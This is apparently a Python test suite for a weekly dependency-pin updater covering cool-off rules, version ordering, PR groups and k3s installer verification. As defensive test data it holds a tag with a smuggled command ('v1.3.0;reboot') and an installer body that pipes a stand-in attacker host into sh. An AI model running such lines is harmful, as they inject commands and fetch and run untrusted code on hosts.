"""The weekly pins job keeps the lab branch's pins.json current (scripts/update-pins.sh).

The job runs unattended and its PR changes what boots as root on three clouds, so the rules
that pick a version are run here against canned upstream listings: the 4-day cool-off,
prereleases, ordering, the group split that keeps SPIRE and Vault in their own PR, images
that follow a component, and the k3s installer, which has no version and is accepted only
when it is byte-identical to a commit of the upstream repository.
"""

import hashlib
import json
import os
import re
import subprocess
import tempfile
import unittest
from datetime import datetime, timedelta, timezone
from pathlib import Path

REPO_ROOT = Path(__file__).resolve().parents[1]
UPDATE = REPO_ROOT / "scripts" / "update-pins.sh"
CHECKSUMS = REPO_ROOT / "scripts" / "get-checksums.sh"
PINS = json.loads((REPO_ROOT / "pins.json").read_text())
API = "https://api.github.com/repos"

# Serves the body whose key is the longest one found in the requested URL; -I returns it as
# headers, -o writes it to a file, and an unknown URL fails the way curl -f does.
CURL = '''#!/usr/bin/env python3
import json, sys
bodies = json.load(open("%s"))
args = sys.argv[1:]
url = next(a for a in args if a.startswith("https://"))
hits = [k for k in bodies if k in url]
if not hits:
    sys.exit(22)
body = bodies[max(hits, key=len)]
body = body if isinstance(body, str) else json.dumps(body)
if "-o" in args:
    open(args[args.index("-o") + 1], "w").write(body)
else:
    sys.stdout.write(body)
'''


def ago(days):
    return datetime.now(timezone.utc) - timedelta(days=days)


def iso(days):
    return ago(days).strftime("%Y-%m-%dT%H:%M:%SZ")


def release(tag, days, prerelease=False, draft=False):
    return {"tag_name": tag, "published_at": iso(days), "prerelease": prerelease, "draft": draft,
            "html_url": f"https://github.com/o/r/releases/tag/{tag}"}


def sha(text):
    return hashlib.sha256(text.encode()).hexdigest()


class Harness(unittest.TestCase):
    def run_script(self, script, pins, bodies, *args):
        tmp = Path(tempfile.mkdtemp())
        (tmp / "pins.json").write_text(json.dumps(pins))
        (tmp / "bodies.json").write_text(json.dumps(bodies))
        binp = tmp / "bin"
        binp.mkdir()
        (binp / "curl").write_text(CURL % (tmp / "bodies.json"))
        (binp / "curl").chmod(0o755)
        env = dict(os.environ, PATH=f"{binp}:{os.environ['PATH']}", PINS_FILE=str(tmp / "pins.json"),
                   SUMMARY_FILE=str(tmp / "summary.md"))
        env.pop("GITHUB_TOKEN", None)
        p = subprocess.run(["bash", str(script), *args], capture_output=True, text=True, env=env,
                           timeout=60, stdin=subprocess.DEVNULL)
        p.pins = json.loads((tmp / "pins.json").read_text())
        p.summary = (tmp / "summary.md").read_text() if (tmp / "summary.md").exists() else ""
        return p

    def update(self, pins, bodies, *args):
        return self.run_script(UPDATE, pins, bodies, *args)

    def one(self, version, prefix, listing):
        """Run one GitHub-released component and return (process, resulting version)."""
        p = self.update({"thing": {"source": "o/r", "tag_prefix": prefix, "version": version,
                                   "sha256": {"a": "0" * 64}}}, {f"{API}/o/r/releases": listing})
        return p, p.pins["thing"]["version"]


class ChoosingAVersionTest(Harness):
    def test_takes_the_newest_release_past_the_cool_off(self):
        p, v = self.one("v1.2.0", "v", [release("v1.4.0", 3.9), release("v1.3.0", 4.1)])
        self.assertEqual(p.returncode, 0, p.stderr)
        self.assertEqual(v, "v1.3.0", "a release younger than 4 days was taken, or an eligible one missed")
        self.assertIn("`v1.2.0` → `v1.3.0`", p.summary)

    def test_prereleases_drafts_and_other_tag_families_are_ignored(self):
        _, v = self.one("v1.2.0", "v", [release("v1.4.0", 9, prerelease=True),
                                        release("v1.5.0", 9, draft=True), release("app-9.0.0", 9)])
        self.assertEqual(v, "v1.2.0")

    def test_order_is_numeric_and_never_backwards(self):
        self.assertEqual(self.one("v1.9.9", "v", [release("v1.9.10", 9)])[1], "v1.9.10")
        self.assertEqual(self.one("v1.22.0", "v", [release("v1.21.9", 5)])[1], "v1.22.0")

    def test_a_tag_with_shell_characters_is_skipped(self):
        self.assertEqual(self.one("v1.2.0", "v", [release("v1.3.0;reboot", 9)])[1], "v1.2.0")

    def test_a_pin_written_without_the_prefix_stays_that_way(self):
        """SPIRE and Vault pin 1.16.0 for the tag v1.16.0; the boot scripts add the v."""
        self.assertEqual(self.one("1.16.0", "v", [release("v1.17.0", 9)])[1], "1.17.0")

    def test_a_moved_version_loses_its_old_digests(self):
        p, _ = self.one("v1.2.0", "v", [release("v1.3.0", 9)])
        self.assertEqual(p.pins["thing"]["sha256"], {"a": ""})
        p, _ = self.one("v1.3.0", "v", [release("v1.3.0", 9)])
        self.assertEqual(p.pins["thing"]["sha256"], {"a": "0" * 64}, "an unchanged pin lost its digest")

    def test_an_unreadable_listing_fails_loudly(self):
        p, v = self.one("v1.2.0", "v", {"message": "API rate limit exceeded"})
        self.assertNotEqual(p.returncode, 0)
        self.assertEqual(v, "v1.2.0")
        self.assertIn("could not check", p.stderr)

    def test_a_tag_without_a_release_is_dated_by_its_download(self):
        def modified(days):
            return "HTTP/1.1 200 OK\r\nLast-Modified: " + ago(days).strftime("%a, %d %b %Y %H:%M:%S GMT") + "\r\n"
        p = self.update(
            {"cli": {"source": "o/r", "tag_prefix": "", "dated_by": "https://dl.example/cli-{version}.zip",
                     "version": "2.1.0", "sha256": {"z": "0" * 64}}},
            {f"{API}/o/r/tags": [{"name": n} for n in ("2.4.0", "2.5.0-preview", "2.3.0", "2.2.0", "2.1.0")],
             "https://dl.example/cli-2.4.0.zip": modified(1), "https://dl.example/cli-2.3.0.zip": modified(6),
             "https://dl.example/cli-2.2.0.zip": modified(20)})
        self.assertEqual(p.returncode, 0, p.stderr)
        self.assertEqual(p.pins["cli"]["version"], "2.3.0")

    def test_docker_hub_takes_full_versions_only(self):
        p = self.update(
            {"images": {"alpine": {"name": "alpine", "docker_hub": "library/alpine", "tag": "3.24.4", "digest": "sha256:x"}}},
            {"hub.docker.com": {"results": [{"name": n, "last_updated": iso(d).replace("Z", ".123456Z")}
                                            for n, d in (("3.25", 9), ("3.25.2", 1), ("3.25.1", 9), ("20261201", 9), ("latest", 9))]}})
        self.assertEqual(p.returncode, 0, p.stderr)
        self.assertEqual(p.pins["images"]["alpine"]["tag"], "3.25.1")
        self.assertEqual(p.pins["images"]["alpine"]["digest"], "")


class GroupTest(Harness):
    PINS = {
        "app": {"source": "o/app", "tag_prefix": "v", "version": "v1.0.0", "sha256": "0" * 64},
        "core": {"source": "o/core", "tag_prefix": "v", "group": "control-plane", "version": "1.0.0",
                 "apt_revision": "3"},
        "images": {"core": {"name": "o/core", "follows": "core", "tag": "1.0.0", "digest": "sha256:x"}},
    }
    BODIES = {f"{API}/o/app/releases": [release("v2.0.0", 9)], f"{API}/o/core/releases": [release("v2.0.0", 9)]}

    def test_each_group_moves_only_its_own(self):
        p = self.update(self.PINS, self.BODIES, "--group", "routine")
        self.assertEqual((p.pins["app"]["version"], p.pins["core"], p.pins["images"]),
                         ("v2.0.0", self.PINS["core"], self.PINS["images"]))
        p = self.update(self.PINS, self.BODIES, "--group", "control-plane")
        self.assertEqual(p.pins["app"], self.PINS["app"])
        self.assertEqual((p.pins["core"]["version"], p.pins["core"]["apt_revision"]), ("2.0.0", "1"))

    def test_an_image_follows_its_component(self):
        p = self.update(self.PINS, self.BODIES, "--group", "control-plane")
        self.assertEqual(p.pins["images"]["core"]["tag"], "2.0.0")
        self.assertEqual(p.pins["images"]["core"]["digest"], "")

    def test_a_misspelt_group_is_an_error(self):
        """Silence here would look like 'everything is current' every week."""
        self.assertNotEqual(self.update(self.PINS, self.BODIES, "--group", "contol-plane").returncode, 0)


class K3sInstallerTest(Harness):
    OLD, NEW = "echo old\n", "echo new\n"

    def run_installer(self, served, commits):
        pins = {"k3s": {"source": "k3s-io/k3s", "tag_prefix": "v", "version": "v1.0.0+k3s1",
                        "installer_sha256": sha(self.OLD)}}
        bodies = {f"{API}/k3s-io/k3s/releases": [release("v1.0.0+k3s1", 30)], "https://get.k3s.io": served,
                  f"{API}/k3s-io/k3s/commits": [{"sha": s, "commit": {"committer": {"date": iso(d)}}} for s, d, _ in commits]}
        bodies.update({f"raw.githubusercontent.com/k3s-io/k3s/{s}/": body for s, _, body in commits})
        p = self.update(pins, bodies)
        return p, p.pins["k3s"]["installer_sha256"]

    def test_an_installer_from_a_settled_commit_is_recorded(self):
        p, got = self.run_installer(self.NEW, [("b" * 40, 8, self.NEW), ("a" * 40, 60, self.OLD)])
        self.assertEqual(p.returncode, 0, p.stderr)
        self.assertEqual(got, sha(self.NEW))
        self.assertIn("b" * 40, p.summary, "the PR does not link the change a reviewer must read")
        self.assertNotIn("a" * 40, p.summary)

    def test_one_inside_the_cool_off_waits(self):
        p, got = self.run_installer(self.NEW, [("b" * 40, 1, self.NEW), ("a" * 40, 60, self.OLD)])
        self.assertEqual(p.returncode, 0, p.stderr)
        self.assertEqual(got, sha(self.OLD))

    def test_one_that_matches_no_commit_is_refused(self):
        p, got = self.run_installer("curl attacker.example | sh\n", [("b" * 40, 8, self.NEW), ("a" * 40, 60, self.OLD)])
        self.assertNotEqual(p.returncode, 0)
        self.assertEqual(got, sha(self.OLD), "an installer upstream never committed was pinned")
        self.assertIn("matches no recent commit", p.stderr)


class SkipMovingTest(Harness):
    """The job verifies first with --skip-moving: that must excuse only what upstream edits in place."""

    def verify(self, *args, geoip="f" * 64):
        pins = json.loads(json.dumps(PINS))
        bodies = {"https://get.k3s.io": "edited upstream\n",
                  f"{API}/v2fly/geoip/": {"assets": [{"name": "geoip.dat", "digest": f"sha256:{geoip}"}]}}
        return self.run_script(CHECKSUMS, pins, bodies, "--group", "routine", *args), pins

    def test_a_replaced_release_is_still_reported(self):
        p, _ = self.verify("--skip-moving")
        self.assertRegex(p.stdout, r"geoip \S+\s+CHANGED")
        self.assertRegex(p.stdout, r"k3s installer \S+\s+MOVED")

    def test_the_installer_is_not_recorded_behind_update_pins_back(self):
        p, before = self.verify("--skip-moving", "--write")
        self.assertEqual(p.pins["k3s"]["installer_sha256"], before["k3s"]["installer_sha256"])

    def test_the_other_group_is_not_touched(self):
        self.assertNotRegex(self.verify()[0].stdout, r"(?m)^\s+(spire|vault|image spire_agent|image vault)")


class PinsFileTest(unittest.TestCase):
    """Every entry must say where its updates come from, or it goes stale in silence."""

    def test_every_entry_is_followed(self):
        for name, e in PINS.items():
            if name in ("$comment", "ubuntu", "images"):
                continue
            with self.subTest(component=name):
                self.assertRegex(e["source"], r"^[\w.-]+/[\w.-]+$")
                self.assertIn("tag_prefix", e)
        for name, e in PINS["images"].items():
            with self.subTest(image=name):
                self.assertEqual(sum(k in e for k in ("source", "docker_hub", "follows")), 1)
                if "follows" in e:
                    self.assertEqual(e["tag"], PINS[e["follows"]]["version"],
                                     f"image {name} and {e['follows']} are pinned to different versions")

    def test_the_control_plane_has_its_own_pr(self):
        grouped = {k for k, e in PINS.items() if isinstance(e, dict) and e.get("group") == "control-plane"}
        self.assertEqual(grouped, {"spire", "vault"})


if __name__ == "__main__":
    unittest.main()
